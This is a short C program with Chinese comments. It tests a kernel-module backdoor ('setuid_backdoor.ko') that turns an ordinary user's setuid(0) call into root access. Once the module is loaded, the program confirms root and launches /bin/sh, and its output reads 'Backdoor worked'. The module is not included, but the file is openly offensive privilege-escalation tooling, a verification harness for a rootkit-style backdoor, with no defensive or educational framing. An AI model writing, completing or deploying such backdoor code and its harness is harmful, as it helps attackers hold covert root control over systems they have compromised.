/*
 * 测试 setuid 后门：以普通用户运行此程序（或 setuid 非 root 的可执行文件）。
 * 加载 setuid_backdoor.ko 后，本程序调用 setuid(0) 会被内核后门提权为 root。
 *
 * 编译: gcc -o test_setuid_backdoor test_setuid_backdoor.c
 * 运行: ./test_setuid_backdoor   （先 insmod setuid_backdoor.ko）
 */
#include <stdio.h>
#include <unistd.h>
#include <errno.h>
#include <string.h>

int main(void)
{
	uid_t before, after;

	before = getuid();
	printf("before setuid(0): uid=%u (euid=%u)\n", (unsigned)before, (unsigned)geteuid());

	if (setuid(0) != 0) {
		printf("setuid(0) failed: %s\n", strerror(errno));
		return 1;
	}

	after = getuid();
	printf("after setuid(0):  uid=%u (euid=%u)\n", (unsigned)after, (unsigned)geteuid());

	if (after == 0)
		printf("=> Backdoor worked, now root. Running shell...\n");
	else
		printf("=> Still not root (module not loaded?)\n");

	/* 若已是 root，可起 shell 验证 */
	if (after == 0) {
		char *argv[] = { "/bin/sh", NULL };
		execve("/bin/sh", argv, NULL);
	}
	return 0;
}
